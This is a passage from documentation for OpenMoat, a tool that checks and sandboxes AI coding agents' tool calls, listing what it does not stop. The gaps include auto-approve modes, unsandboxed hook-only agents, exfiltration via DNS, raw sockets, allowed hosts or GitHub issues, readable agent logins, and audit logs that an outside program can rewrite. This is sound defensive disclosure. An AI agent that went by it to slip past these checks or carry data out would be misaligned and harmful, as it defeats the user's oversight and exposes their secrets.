# Limits

[README](../README.md) · [Docs index](README.md) · [openmoat.dev/docs](https://openmoat.dev/docs/)

> [!NOTE]
> **Read this when** you want to know what OpenMoat does not stop, before you rely on it.

**On this page:** [Approvals and prompts](#approvals-and-prompts) · [Sandboxes and allowed code](#sandboxes-and-allowed-code) · [What the hook does not see](#what-the-hook-does-not-see) · [When an agent skips or changes the check](#when-an-agent-skips-or-changes-the-check) · [Limits of single checks](#limits-of-single-checks) · [Snapshots and restore](#snapshots-and-restore)

OpenMoat checks the tool calls an agent's hook reports. It does not confine every call.
If its own check errors or hangs, OpenMoat blocks the call; the agents that still run a
call when the hook fails are listed under
[When an agent skips or changes the check](#when-an-agent-skips-or-changes-the-check).
Each agent's gaps and the reasons are in
[THREAT_MODEL.md §5](THREAT_MODEL.md#5-known-limitations).

## Approvals and prompts

- **A call runs unasked in a mode the hook is not shown.** In auto-approve modes
  (`--dangerously-skip-permissions`, Run Everything) only `deny` and `review` stop a call.
  The default policy's `unattended: review` (`openmoat policy upgrade` offers it to an
  older policy) holds a deferred call where the hook is shown
  the mode, and a review there is a deny that says how to approve it wherever the agent
  would not ask (POLICY.md §5.4, ADR-102, ADR-134). In Claude Code's `acceptEdits` and
  in Qwen Code's modes the hold is the agent's prompt, so it holds only while someone
  answers it. Claude Code's `auto` is not counted: its own checker decides a deferred
  call there, and OpenMoat's `deny` and `review` apply as in any mode. Where the hook is not shown the mode, a deferred call still
  runs unasked, and where the agent also approves reviews itself (OpenCode 2's `--auto`,
  Antigravity CLI's `--dangerously-skip-permissions`, Hermes Agent's `/yolo`; GitHub
  Copilot CLI's `--allow-all-tools` is not documented either way) so does a review:
  OpenMoat cannot tell such a run from one a person watches, so it does not deny there.
  Use `openmoat run`, or the agent's own setting that refuses the mode (Gemini CLI's
  `security.disableYoloMode: true`). Agent by agent:

  <!-- generated:hosts-unattended -->
  | Agent | The hook is shown | A call held there (`unattended: review`) | Not shown to the hook | Source |
  |---|---|---|---|---|
  | Claude Code | permission mode `bypassPermissions`; `acceptEdits` for a file edit and `mkdir`, `touch`, `rm`, `rmdir`, `mv`, `cp`, `sed` | in `bypassPermissions`: a deny that says how to approve it; in `acceptEdits`: the agent's prompt to the person | nothing known | [1](https://code.claude.com/docs/en/hooks) [2](https://code.claude.com/docs/en/settings) |
  | Codex | permission mode `bypassPermissions` | a deny that says how to approve it | nothing known | [1](https://learn.chatgpt.com/docs/hooks) [2](https://github.com/openai/codex/blob/rust-v0.166.0/codex-rs/core/src/hook_runtime.rs) |
  | Cursor | nothing | none seen: the agent decides | Run Everything (auto-run) and the CLI's headless runs; what Cursor does with a hook's `ask` there is not documented | [1](https://cursor.com/docs/agent/hooks) |
  | OpenClaw | nothing | none seen: the agent decides | the approval settings of OpenClaw's own tools: a call OpenMoat defers runs as those settings say | [1](https://docs.openclaw.ai/plugins/hooks/tool-policy) |
  | GitHub Copilot CLI | `COPILOT_ALLOW_ALL` set | a deny that says how to approve it | `--allow-all-tools`, `--allow-all` (`--yolo`) and the in-session `/allow-all` (`/yolo`, `/permissions allow-all`): a call OpenMoat defers runs unasked, and whether Copilot still asks about a review there is not documented; autopilot denies a review itself | [1](https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-hooks-reference) [2](https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-programmatic-reference) [3](https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-command-reference) |
  | pi | `hasUI: false` (print and JSON mode) | a deny that says how to approve it | nothing known | [1](https://github.com/earendil-works/pi/blob/main/packages/coding-agent/CHANGELOG.md) |
  | Gemini CLI | nothing | none seen: the agent decides | `--yolo` and `--approval-mode=yolo`, flags of one run (YOLO cannot be saved in the settings; `security.disableYoloMode: true` refuses it), and `general.defaultApprovalMode: auto_edit`, which approves edit tools unasked; a review is still put to the person in both | [1](https://geminicli.com/docs/hooks/reference/) [2](https://geminicli.com/docs/reference/configuration/) |
  | OpenCode | nothing | none seen: the agent decides | OpenCode 2's `--auto` (and the hidden `--yolo` and `--dangerously-skip-permissions`), which approves OpenMoat's review as it approves OpenCode's own prompts; a call OpenMoat defers is left to OpenCode's rules, which allow most tools by default | [1](https://opencode.ai/docs/plugins) [2](https://opencode.ai/docs/cli/) |
  | Hermes Agent | `HERMES_YOLO_MODE` set; a setting in the hook file | a deny that says how to approve it | the in-session `/yolo` toggle and a `hermes -z` one-shot run, which approve a review unseen | [1](https://github.com/NousResearch/hermes-agent/releases/tag/v0.23.0) |
  | Cline CLI | nothing | none seen: a review is a deny that says how to approve it in every mode, a deferred call is not held | `--auto-approve`, on by default, so a call OpenMoat defers usually runs unasked whether or not a person watches; `--yolo` runs no hooks at all | [1](https://github.com/cline/cline/blob/cli-v3.0.74/sdk/packages/core/src/hooks/hook-file-hooks.ts) |
  | goose | `GOOSE_MODE=auto` | a deny that says how to approve it | autonomous mode when no `GOOSE_MODE` variable sets it: goose's default, a mode saved with `goose configure` and the in-session `/mode auto`, so a call OpenMoat defers usually runs unasked whether or not a person watches | [1](https://github.com/block/goose/blob/main/documentation/docs/guides/managing-tools/goose-permissions.md) [2](https://github.com/block/goose/blob/main/documentation/docs/guides/environment-variables.md) |
  | Antigravity CLI | a setting in `settings.json` | a deny that says how to approve it | `--dangerously-skip-permissions`, a flag of one run, which approves its requests unseen (a review included) | [1](https://antigravity.google/docs/permissions/) [2](https://antigravity.google/docs/cli/reference) |
  | Qwen Code | permission mode `yolo`, `auto`; `auto_edit` for a file edit | in `yolo`, `auto`, `auto_edit`: the agent's prompt to the person | nothing known | [1](https://qwenlm.github.io/qwen-code-docs/en/users/features/hooks/) [2](https://qwenlm.github.io/qwen-code-docs/en/users/features/approval-mode/) |
  | Crush | nothing | none seen: a review is a deny that says how to approve it in every mode, a deferred call is not held | `--yolo`, which skips every permission prompt, and the tools `permissions allow` names: a call OpenMoat defers runs unasked there | [1](https://github.com/charmbracelet/crush/blob/main/docs/hooks/README.md) [2](https://github.com/charmbracelet/crush/blob/main/README.md) |
  | Continue CLI | nothing | none seen: a review is a deny that says how to approve it in every mode, a deferred call is not held | `cn`'s own permission settings: a call OpenMoat defers runs as they say | [1](https://github.com/continuedev/continue) |
  <!-- /generated -->
- **Some agents cannot prompt.** Codex, OpenCode 1, goose, the Cline CLI (where the deny
  also ends Cline's run), Cursor's file tools, pi in print and JSON mode, and Hermes Agent
  in YOLO mode receive a `review` as a deny that says how to approve the call
  (`openmoat`, or `openmoat allow --last`), and so does GitHub Copilot CLI run with
  `COPILOT_ALLOW_ALL`; in autopilot it turns a review into a deny itself.
- **A remote approval after the hook's wait answers the next try, not the prompt.**
  With a channel connected ([APPROVALS.md](APPROVALS.md)) and `openmoat approvals
  listen` running, the hook waits up to 20 seconds (at most 25, less where the agent's
  hook time limit is shorter) for the answer; after that an agent that prompts shows its
  prompt, and an approval from the phone lets the same call run once when the agent
  tries it again before the request expires. Answers arrive only while `openmoat
  approvals listen` runs (in a terminal, or as the service `openmoat approvals install`
  writes on macOS and Linux), anyone who controls an approver's Telegram account can
  approve, and the redacted call is sent to Telegram.
- **OpenCode 2's `--auto` approves OpenMoat's reviews** as it approves OpenCode's own,
  and OpenMoat's plugin cannot tell. OpenCode before 1.3.4 is not supported:
  `openmoat init` does not set it up and `openmoat status` says to upgrade.
- **A rule given `--for` ends for the hook first.** The hook leaves it out from the moment
  its time is up. The agents' sandbox settings keep it until `openmoat allow --prune` or
  `openmoat sandbox sync` rewrites them (`openmoat doctor` shows them as out of date), and
  an `openmoat run` session or `openmoat proxy` started before the end keeps it until it
  stops. The end follows the machine's clock: moving the clock forward ends a rule early,
  moving it back makes it last longer by as much, and moving it back to before the rule
  was given ends it.
- **The gate's code proves that whoever types it holds your authenticator app, not who
  they are, and only where its secret stays hidden.** With `openmoat gate setup`, a command that loosens the policy also asks for
  a code from your authenticator app (ADR-117). The secret is a file in `~/.moat`,
  readable by your account alone and denied to agents' own calls; a program running as
  you outside every hook and sandbox can read it, or delete it and turn the gate off. If
  your app no longer has the OpenMoat entry, you delete the two files yourself
  (`~/.moat/audit.key.gate` and `~/.moat/gate.json`), which turns the gate off, and set it
  up again ([USAGE.md](USAGE.md#if-you-can-no-longer-get-a-code)). Approving one held call is not a policy change and asks no code.

## Sandboxes and allowed code

- **Outside an OS sandbox, the hook decides alone.** For hook-only agents (OpenClaw,
  GitHub Copilot CLI, pi, Gemini CLI, OpenCode, Hermes Agent, the Cline CLI, goose, the
  Antigravity CLI, Qwen Code, Crush, and
  Claude Code and Cursor on native Windows), an allowed call runs with your permissions,
  so a classifier mistake is a bypass. `openmoat status` and `openmoat doctor` name the
  `openmoat run` command that puts each of them in an OS sandbox, or say why there is none
  (macOS before 13, Linux without bubblewrap; on Windows the command starts a preview tier
  that holds writes, and after `openmoat agent-account setup` denied reads in your
  profile and the network but name lookups too, below; the Continue CLI has no command, nor has OpenClaw on
  Windows, [SANDBOX.md](SANDBOX.md#agents-openmoat-writes-no-sandbox-for)). The
  Antigravity CLI, the Cline CLI and OpenCode have no command anywhere (ADR-147): `agy`
  listens on a port of its own choosing, which the run refuses, and the Bun builds of
  Cline and OpenCode stopped at start under it in the weekly job; on Linux the likely
  cause is their read of `/proc/self/maps`, which the run keeps closed, and on macOS the
  cause is not known.
  The end-to-end tests prove the command with a stand-in program; the weekly job starts
  the real agents with it (ADR-136): goose and GitHub Copilot CLI have a passing run
  recorded on Linux and macOS, and Gemini CLI on Linux; no other agent has one yet.
  Confining stays your choice: `openmoat init` asks per agent and `openmoat confine` turns
  it on later; until then each such agent's row says `protection 0/100`. `init`'s answer
  on Enter is no unless `openmoat run` scores 100/100 here and the agent's spec records a
  passing real run on this system; on Windows it is always no, since the weekly job runs
  no real agent there. A pass shows one call working and one secret read refused under
  the boundary, not every directory or feature an agent uses. Claude Code's sandbox covers only `Bash`,
  `PowerShell` and `Monitor`; its file tools, `WebFetch` and MCP servers run outside it.
  Cursor runs some commands outside its sandbox.
- **OpenClaw under `openmoat run` confines the Gateway only (preview, ADR-108 §7).**
  `--listen` lets the sandbox serve one loopback port; nothing inside a sandbox can
  connect to it, so the sandboxed-start shim confines `openclaw gateway` and every other
  `openclaw` command (the Gateway's clients, `openclaw agent --local` included) starts
  with the hook only. The browser tool's own control port is not granted, so the browser
  tool does not start in the sandbox; a Gateway installed as a launchd or systemd service
  does not go through the shim. Linux without a network namespace and Windows refuse
  `--listen`.
- **`openmoat run` on Windows, without the agent account, holds writes and the process
  tree only (preview, ADR-115).**
  A write-restricted token refuses writes outside the project, the run's temp directory
  and `--write` paths, and a job ends every process the agent started. Not covered:
  **reads** (the token is checked on writes only, so secrets, other agents' logins and
  OpenMoat's state are readable to commands and the hook alone decides them); **the
  network** (no Windows Filtering Platform filter: a program that ignores `HTTP_PROXY`
  connects directly); anything whose access list grants `Everyone` write; denied places
  inside the project below its top, matched by a glob, or made after the run started; the
  tool-shell wrapper (tool commands keep the relay token); batch files (`.cmd`/`.bat`,
  such as npm shims) are not started. The first run in a folder leaves an inherited
  access-list entry on it for a SID no account has, and keeps it; adding it to a large
  tree takes a while once. A run under the token scores at most 55/100, so
  `require.run: full-boundary` and `sandbox.strict: true` refuse there. No real agent has
  been run under it yet: the tests start `cmd.exe`
  ([SANDBOX.md](SANDBOX.md#openmoat-run-on-windows-preview)).
- **The Windows agent account holds reads in your profile only, and the network but name
  lookups (preview, ADR-129).** After `openmoat agent-account setup` the agent runs as an
  account of its own: Windows refuses its reads of the literal places the policy denies in
  your profile and the write roots that exist when the run starts, and its Windows
  Filtering Platform filters refuse every connection and listen but one to the run's proxy
  on loopback. Not covered: globs, places made later, places outside your profile
  (readable to any account through the system's own lists); name lookups, which go
  through Windows' DNS Client service under its own account and so leave the machine (the
  record's `dns` downgrade); programs of another local user listening on the eight proxy
  ports the filters permit; and secrets in Windows Credential Manager, which are not the
  account's (an agent that keeps its login there signs in again). A command line longer
  than 1024 characters is refused. Setup changes the machine (an account, two HKLM values,
  a persistent filtering provider, sublayer and eight filters, an inherited read entry on
  your profile); `openmoat agent-account remove` undoes it. Such a run scores 95/100: its
  name lookups lack `windows_dns`'s 5 points (ADR-135). It scores 70/100 after a setup that
  has no filters yet (`openmoat agent-account setup` again adds them) or from a terminal
  that cannot read them back.
- **On Windows, `sandbox.strict: true` and `require.run: full-boundary` refuse every
  run.** Nothing in OpenMoat holds name lookups there yet, and a lookup alone can carry
  data out in the name it asks for, so no Windows run has the whole boundary (ADR-135).
  The refusal says so. To run the agent there, turn strict mode or the requirement off,
  or run the agent in WSL2, where Linux's tier lets no lookup leave but through the proxy.
- **`require.run: full-boundary` is about `openmoat run`.** It refuses a run without an OS
  sandbox, on Linux without the Isolated tier (ADR-080), and a run whose name lookups
  leave the machine (Windows, ADR-135). An agent started without
  `openmoat run` is not refused
  ([POLICY.md §9.3](POLICY.md#93-requiring-openmoat-runs-full-boundary-requirerun)).
- **The protection score counts kernel features, not how well they hold.** It says which
  of the features `openmoat run` can use are in force, weighted to 100; a bug in one of
  them, or in OpenMoat's rules for it, does not lower it. It compares runs on one system,
  not systems, and the hook alone scores 0. `sandbox.strict: true` refuses any run below
  100, so on Linux before 7.2 (Landlock ABI 10) and on Windows it refuses every run; it is read from your
  own policy only and, like `require.run`, says nothing about an agent started without
  `openmoat run` ([SANDBOX.md](SANDBOX.md#the-protection-score-and-strict-mode), ADR-108).
- **`openmoat run` scrubs the environment only when asked.** With `sandbox.env: scrubbed`,
  `--scrub-env` or `require.run: full-boundary`, only an allowlist of variables reaches the
  agent ([POLICY.md §9.6](POLICY.md#96-the-environment-openmoat-run-passes-on-sandboxenv),
  ADR-105). It is off by default for now, so otherwise every variable reaches the agent
  (a brokered secret's holds its placeholder) and one line warns. Scrubbed, an agent's
  own key stays on the list, so its commands can read that key; a value kept in a file or
  keychain is outside it; a tool that needs a variable no list names stops working until
  you add the name. An agent started without `openmoat run`, and its commands, get your
  whole environment: Claude Code's and Codex's own switches for this are not set by
  OpenMoat yet.
- **A required protection level is checked where the hook runs.** With `require:`
  ([POLICY.md §9.2](POLICY.md#92-required-protection-level-require)) the guard denies every
  call of an agent below the level, but it only sees what it can tell from inside one
  call without starting a process: that its hook runs, that the lock still pins the hook
  entries as `openmoat init` wrote them, whether the call came through `openmoat run`,
  and whether OpenMoat's sandbox settings for the agent are in place (the answer kept per
  lock). It cannot see a hook that does not run (turned off in the agent's settings, a
  plugin the agent did not load, an agent that runs a call when the hook fails): no call
  reaches it to deny. `openmoat status` and `openmoat doctor` show those agents as below
  the level, and `openmoat run` refuses them, but an agent started on its own keeps
  running. `hook-and-os-sandbox` means OpenMoat's sandbox settings are in force, not that
  every call is confined (Claude Code's file tools, `WebFetch` and MCP servers run
  outside its sandbox). The kept sandbox answer lives in `~/.moat`, so a program that runs
  as you outside any sandbox can change it, as it can change the policy.
- **Under `openmoat run`, the agent's own login is readable to the commands it runs.**
  Every OS sandbox denies the agents' login and key files (`agent-credentials`) to the
  commands an agent runs; Claude Code's, Codex's and Cursor's sandboxes confine only those
  commands, so the agent still signs in. `openmoat run` holds the agent itself, so it
  keeps that agent's own login readable, and code inside an allowed command can read it
  there; other agents' logins stay denied. An API-key login can go through the broker
  instead ([BROKER_LOGINS.md](BROKER_LOGINS.md)); an OAuth login cannot
  ([ADR-054](adr/ADR-054-agent-credentials-in-sandboxes.md)). For agents with no OS
  sandbox of their own, the hook denies a call that names a login file, but a program an
  allowed command runs can read it. Cursor's documentation names no login file; the
  paths denied for it (`~/.cursor/auth.json`, `~/.config/cursor/auth.json`) are those
  its staff give on its forum, and a moved `XDG_CONFIG_HOME` is not followed
  ([ADR-141](adr/ADR-141-credentials-for-hook-only-sessions.md)).
- **On Linux, an agent's own sandbox can fail every command where user namespaces are
  refused.** Claude Code's, Codex's and Cursor's sandboxes need to create user
  namespaces as the user, and Claude Code's needs `bwrap` and `socat` on `PATH`
  ([SANDBOX.md](SANDBOX.md#what-each-agents-sandbox-needs-on-linux)). Where Ubuntu's
  AppArmor restriction, `user.max_user_namespaces=0`, Debian's
  `kernel.unprivileged_userns_clone=0` or a container refuses them, Claude Code's
  commands fail, Codex's sandboxed commands do not start and Cursor asks before each
  command; the hook still decides each call. `openmoat doctor` and `openmoat status` say
  so and name the fixes, which are the machine's: no policy setting leaves one agent's
  sandbox off yet. Ubuntu's `bwrap-userns-restrict` AppArmor profile lets bubblewrap
  create its namespaces but takes every capability from what it starts, so Claude
  Code's seccomp step, which makes a user namespace inside bubblewrap's, fails under it
  whatever `kernel.apparmor_restrict_unprivileged_userns` says (GitHub's
  `ubuntu-latest` runner loads it, #784); the fix is the profile Claude Code's
  documentation gives in its place
  ([SANDBOX.md](SANDBOX.md#what-each-agents-sandbox-needs-on-linux)). The checks see
  that profile from the kernel's list where they may read it, else from
  `/etc/apparmor.d/`; one loaded by hand and not installed there is not seen, and
  they never create a nested namespace to test. Cursor's desktop app has an AppArmor profile of its own, which the check does
  not read, so with the restriction on and no `bwrap` installed it may warn for Cursor
  where Cursor's sandbox starts.
- **On Linux without bubblewrap, nothing can be created at the top of the project, and
  deeper denied paths stay open.** Landlock grants a folder with everything in it, so
  where `openmoat run` gets no network namespace (bubblewrap missing or blocked) it grants
  the project entry by entry (ADR-090): `.env` there is unreadable and `.git` and `.moat`
  read-only, but commands cannot create, rename or remove anything directly at the
  project's top (a new file, a `target/` that does not exist yet), and a `.env` or nested
  `.git` in a subfolder stays readable and writable; `openmoat run` names each such path
  when it starts and `openmoat doctor` warns. With bubblewrap, the Lightweight tier's
  network namespace covers the project as the Isolated tier does, and `git commit` inside
  the run fails there as under `--isolate` and on macOS. `openmoat run` starts the
  Isolated tier by default where bubblewrap works (ADR-080); the Lightweight tier runs with
  `--no-isolate` or where bubblewrap is missing or blocked, and then `openmoat run` says so
  when it starts, records it in the audit log and `openmoat doctor` warns. In every Linux
  tier, a `.env` created after the start where nothing stood (`.env.local`) stays readable
  to commands. The Isolated
  tier shows the agent only the project, the read roots and `--write` paths, so an agent
  whose runtime lives elsewhere in the home (a `node` under `~/.nvm`) can fail to start in
  it until that directory is in `sandbox.read_roots`; this was not tried with every agent.
  An agent's hook settings in the
  project (`.gemini/settings.json`, `.claude/settings.local.json`, …) are protected where
  the agent gets a network namespace, missing ones by a read-only `{}` placeholder for the
  session; without a namespace those at the top and in the folders holding them cannot be
  created, and one deeper that a command creates is named when the agent exits.
- **macOS's Isolated tier is a preview that needs your own guest image.** `openmoat run
  --isolate` (or `--vm`) on macOS starts the agent in a Linux guest (ADR-146), but only
  with a kernel and root image you build and pin in `sandbox.vm` (OpenMoat downloads none)
  and a binary you sign with the `com.apple.security.virtualization` entitlement (the release binaries do not carry it yet); the agent
  must be installed in the image, since the host's macOS program cannot run there. A
  terminal resize is not passed on, `--listen` is not offered, two runs in one project at
  once each manage their own placeholders, and a denied name created during the run
  where no placeholder stood stays open, as on Linux. One boot has been observed, on an
  Intel Mac with the reference image and a test command (ADR-146 "Evidence"); a real
  agent in the guest and Apple silicon Macs have not been tried, and CI cannot boot it:
  GitHub's hosted macOS runners cannot run a nested VM. On Linux `--vm` refuses (ADR-128); Windows has
  neither ([SANDBOX.md](SANDBOX.md#the-vm-boundary)).
- **Under `openmoat run`, a few directories outside the policy's read roots are
  readable (ADR-147).** On macOS the active developer directory (`DEVELOPER_DIR`, else
  `xcode-select`'s choice; a whole Xcode `.app`), which `make`, `git` and `clang` load
  from. For goose, its configuration directory and `~/.agents/plugins`, read-only, so
  goose cannot save a permission granted during the session. None of them can be `/`,
  hold your home or the state directory; deny rules still win over them.
- **macOS's per-user caches stay readable under `openmoat run`.** Commands read and write
  only the run's own temp directory (`TMPDIR`); `/tmp` and macOS's temp folder
  (`/var/folders/…/T`) are not read roots there, nor the Kerberos ticket caches in them. On
  macOS `/var/folders/…/C` and `/var/folders/…/0` stay readable: system libraries and
  Apple's tools read them whatever `TMPDIR` says (compilers' module caches, the Launch
  Services database). They hold caches, not your files. Seatbelt also still lets commands
  read Claude Code's own `/tmp/claude-*`, which the default policy's `agent-temp` rule
  allows. A ticket cache that is no file
  is closed too: on Linux the seccomp filter refuses Unix sockets (`KCM:`, `sssd-kcm`) and
  the kernel keyring (`KEYRING:`), and on macOS the profile allows no ticket service.
  The host sandboxes (Claude Code's, Codex's, Cursor's) still read `/tmp` and
  `/var/folders`, as `sandbox.read_roots` lists them: they use those as their temp
  directory.
- **Allowed scripts and hosts.** An allowed `npm test` runs whatever it contains; the
  sandbox bounds it, OpenMoat does not inspect it. Without a sandbox, a script the
  session wrote needs review before an interpreter runs it, but a test runner, build tool
  or package script (`pytest`, `npm test`, `cargo test`, `make`) running files the session
  wrote does not, nor does a file another session wrote or one written by a program
  whose writes the hook cannot see (the files `tar x` or `unzip` extract, a build's or
  a package manager's output, what a script writes). An allowed host can receive data
  from an allowed command: the proxy checks the host, not what is sent inside HTTPS,
  unless a `requests:` entry it holds names the host and a proxy CA lets it read the
  request (POLICY.md §2.3). The hook reads request rules in the words of `curl`, `wget`,
  HTTPie, `xh`, `gh api` and `gh gist` (and a URL written in inline interpreter code),
  never in a script's own requests, nor in a raw connection a program opens itself
  (`openssl s_client`, `nc`), and no rule reads a request's body. Only GitHub's
  gist endpoints are listed by default, but an issue, a comment or a pull request on any
  public repository, sent with the same token, is as public a channel, and the rules do
  not cover it. On macOS, Go programs (`gh`) read the system keychain rather than
  `SSL_CERT_FILE`, so under the standalone `openmoat proxy` they do not trust the proxy
  CA, and their requests to a host the proxy holds fail closed; the default and the
  `exfil-endpoints` pack keep GitHub's rules in the hook for that reason.
- **A program that runs as you outside any sandbox** can change the policy and
  recompute the lock. Only the OS sandboxes stop that, so hook-only agents do not have
  this protection. The same goes for the audit log: such a program reads the audit key
  (`~/.moat/audit.key`) as easily as it writes the log, so it can rewrite both; the key
  stops only someone who can change the log but not read the key
  ([ADR-101](adr/ADR-101-keyed-audit-chain.md)). It reads the checkpoint signing key
  (`~/.moat/audit.key.ed25519`) too, and can sign checkpoints of a rewritten log; a
  checkpoint copied off the machine before that still shows the rewrite
  ([ADR-110](adr/ADR-110-signed-audit-checkpoints.md)), and so does one a witness on
  another machine cosigned (`openmoat audit checkpoint --witness`,
  [ADR-142](adr/ADR-142-witnessed-audit-checkpoints.md)): the witness refuses a later
  checkpoint of the rewritten log. Events after the last cosigned checkpoint are not
  covered, the witness keys kept on this machine can be swapped by such a program, and
  the witness must be one that has added this log; witnesses that sign only with
  ML-DSA-44 are not read. On Windows the key file is guarded by
  the state directory's access list, not by mode bits, as the other keys are.
- **The check and the call are two moments.** OpenMoat decides on what the call names;
  a file or link that changes between the check and the command running, and hard
  links that already exist, are not seen. Inside `openmoat run` the OS sandbox still
  holds ([THREAT_MODEL](THREAT_MODEL.md), ADR-009).
- **A `command` secret source trusts what the program reads** (preview, POLICY.md §2.2).
  The proxy checks that the agent cannot change the program file, the folders above it
  or a script's interpreter, and pins their digests, but not the files the program loads
  or reads (a script's modules, a program's libraries, its configuration): cover them
  with deny `fs.write` rules too, or use a program that is one file. The standalone
  `openmoat proxy` counts only the project of the folder it was started in as granted
  to the agent, not the write roots of an agent's own sandbox, so a deny rule inside one
  of those still counts there. A hook-only agent's writes
  through a program the hook cannot see are not stopped by those rules; only an OS
  sandbox stops them. On macOS and Linux everything left in the program's process group is
  ended with it; a child that started a session of its own (`setsid`) is not. On Windows
  only the program is ended, and a child it left holding its output keeps one waiting
  thread of the proxy until the child ends.
- **`openmoat guard` does not mask a `command` source's value in its audit rows**
  (preview, ADR-087 §6). Only the proxy has the value, and OpenMoat does not write it to
  a file for the guard to read. A tool call carries the value only if the agent already
  got hold of it; the proxy's own audit rows mask every value it gave. The same holds for
  a `mint` source (ADR-118).
- **A value handed to a `helper:` is readable by the session's commands** (preview,
  POLICY.md §2.2.1, ADR-118). git and the AWS tools are processes the agent starts, so
  any command it runs can start `openmoat credential` as they do and print the minted
  value. The proxy answers only the session's own processes and, for git, only for the
  secret's host, and records every answer (`proxy-helper`); what bounds the value is its
  narrowing (repositories and permissions, a session policy, scopes), its lifetime, and
  the hosts the agent may connect to. Inside a tunnel the proxy does not open, to a host
  the policy allows, a value sent there is not seen. The same holds in a Claude Code
  session `openmoat proxy` serves, whose start hook sets up the helpers too (ADR-141).
  Only a minted value is handed out: a `helper:` secret from `env`, `file`, `keychain` or
  `command` is refused to every helper.
- **HTTPS injection outside `openmoat run` is for Claude Code sessions, by choice**
  (ADR-043, ADR-141). By default the standalone `openmoat proxy` relays a `tls:
  terminate` host's tunnels, so an HTTPS request there keeps the placeholder: under the
  hook alone, an agent gets an HTTPS token only by holding it, or through a helper for
  git and the AWS tools. With `sandbox.proxy_tls_sessions: true` in your own policy and a
  pinned proxy CA, it decrypts and injects for the Claude Code sessions whose start hook
  gave their TLS clients that CA; those clients then trust it for the secrets' hosts.
  Clients that bring their own roots, and Go programs on macOS (`gh`), fail closed there.
  Codex's and Cursor's commands carry no session credential, and the other agents'
  commands do not go through the proxy at all, so neither helpers nor injection reach
  them outside `openmoat run`.
- **The agent's own login stays readable to its child commands** (ADR-054, ADR-118).
  `openmoat run` lets the agent read its own credential so that it can start; the
  commands it runs have the same rights, so they can read that login too. Minting narrows
  the credentials a session is handed, not the one the agent signs in with.
- **GitHub OAuth and personal access tokens cannot be narrowed** (ADR-118). GitHub has no
  call that makes a narrower token from one, such as the token `gh auth token` prints, so
  OpenMoat does not mint from it: a GitHub mint starts from a GitHub App.

## What the hook does not see

- **Tools no hook exposes are not seen**, such as Codex web search and hosted tools,
  and the shell commands you type yourself in OpenCode (`!`).
- **A repository's git configuration runs before any hook.** A `.git/config` that names a
  program (`core.fsmonitor`, a pager, a filter) runs when the editor's or the agent's own
  background git starts; `openmoat status` and `openmoat doctor` name such keys but
  cannot stop them. In the editors, the selection and open file Claude Code adds to a
  prompt are no tool call and are not checked ([IDE.md](IDE.md#not-covered)).
- **`require.run: full-boundary` reports an unprotected MCP server; it cannot stop one.**
  `openmoat status` and `openmoat doctor` show each server as protected or unprotected and
  count an unprotected local one against the setting, but the agent starts its own servers
  ([ADR-077](adr/ADR-077-enforced-run-boundary.md)).
- **Unwrapped MCP servers start before any call is checked.** The agent starts them
  itself, and no hook runs first; when differs per agent and most do not document it
  ([ADR-076](adr/ADR-076-hook-only-os-sandbox-and-mcp-startup.md)). For a server not
  wrapped (`openmoat init` offers to at a terminal; a project's own, one added later or
  one you declined), a changed or new server's tool calls are denied, but its command can
  already have run once, with your permissions. A wrapped server starts only from a
  definition you accepted, in `openmoat run`'s sandbox where it can sandbox; it does not
  start inside `openmoat run`, and `openmoat init` and `openmoat mcp wrap` cannot rewrite every
  agent's files: Hermes Agent's and goose's YAML, and an OpenCode file with comments, are
  named with what to set by hand; a goose extension of inline Python has no command to
  wrap. `openmoat status` lists the
  servers that start outside OpenMoat.
- **The MCP gateway covers stdio servers, and remote servers once a person says yes.**
  `openmoat init` and `openmoat mcp wrap` put `openmoat mcp remote` in place of a remote
  entry in the agents' own files, with the person's consent (preview,
  [ADR-127](adr/ADR-127-remote-mcp-gateway.md),
  [ADR-137](adr/ADR-137-remote-mcp-wrap-and-oauth-sign-in.md)). Not covered: a project's
  own remote entries (shared through its repository, where this machine's `openmoat`
  path means nothing), goose's and Hermes Agent's YAML (named with what to set by hand),
  a transport an agent's spec does not list (Claude Code's `ws`), a URL the gateway never
  reaches (`http` to a name, a `${VAR}` in it), and a remote server the person declined;
  those, plugin servers and managed MCP configuration are checked by the hook alone:
  their definitions are pinned, their calls decided, but nothing pins what they list or
  holds their tokens. A wrapped entry's headers are not sent on: a server that needs them
  needs `openmoat mcp login`. The sign-in uses a client id a person gives or one the
  server registers (no Client ID Metadata Documents), asks no more scopes on its own
  (step-up), and OpenMoat prints the address rather than starting a browser. The gateway
  sends no `Mcp-Param-*` header, resumes no stream, and sends each request on its own
  connection.
- **A package release is read offline, from what the package manager left.** A wrapped
  or unwrapped stdio server's release is recorded when you accept it, from `npx`'s and
  `uv tool`'s own files and an image digest on the command line
  ([ADR-114](adr/ADR-114-mcp-2026-07-28-and-package-provenance.md)). A runner OpenMoat
  does not read (`bunx`, `pnpm dlx`, a global install, a `node` path), an image tag
  without a digest, or a cache that was cleared records nothing or only a tag, and a
  release the package manager installs as the server starts is seen on the next check,
  after that start.
- **MCP 2026-07-28 retries need their own hook decision.** A `tools/call` that answers a
  server's `input_required` result is a new call to the gateway; a host that does not
  run its hook for the retry gets it refused. Sampling through a wrapped server is
  refused unless the policy sets `mcp: { allow_sampling: true }`, and a URL-mode
  elicitation must name an `https` page on a host the policy does not deny; the default
  policy denies hosts it does not list, so a server's own sign-in page is refused until
  you allow its host (`openmoat allow --site <host>`). A tool whose
  schema refers to itself (`$ref` loops, a recursive tree type) or to another document is
  refused.
- **The hook sees an MCP call's arguments, not what the server then does.** A server
  started without `--sandbox` runs with your permissions: a tool that takes no path can
  still read any file you can and write anywhere, and neither the hook nor the gateway
  sees it. `openmoat mcp wrap` starts a server with `--sandbox` where `openmoat run` can
  sandbox (or `openmoat mcp proxy --sandbox` directly); there the operating system refuses
  what the policy's sandbox does not grant, whichever way the server names the file
  (relative path, absolute path, a symbolic link out of its folder), and a write outside
  the project. CI proves this by the files on disk, not by a verdict. A server you start
  with `--no-sandbox`, or where no sandbox is available, has none of this.
- **A browser goes where the page sends it.** A browser MCP call that only opens a page
  defers like `WebFetch`, and OpenMoat checks the URL it names, but not where the page's
  scripts, links and redirects lead next, nor where its name resolves. What the page says
  marks the session as untrusted, so writes to files that run later need review; installs
  and later pages do not.
- **`direnv exec` runs an `.envrc` OpenMoat does not read.** `direnv exec DIR cmd`
  loads the first `.envrc` (or, with `load_dotenv`, `.env`) found from `DIR` upwards,
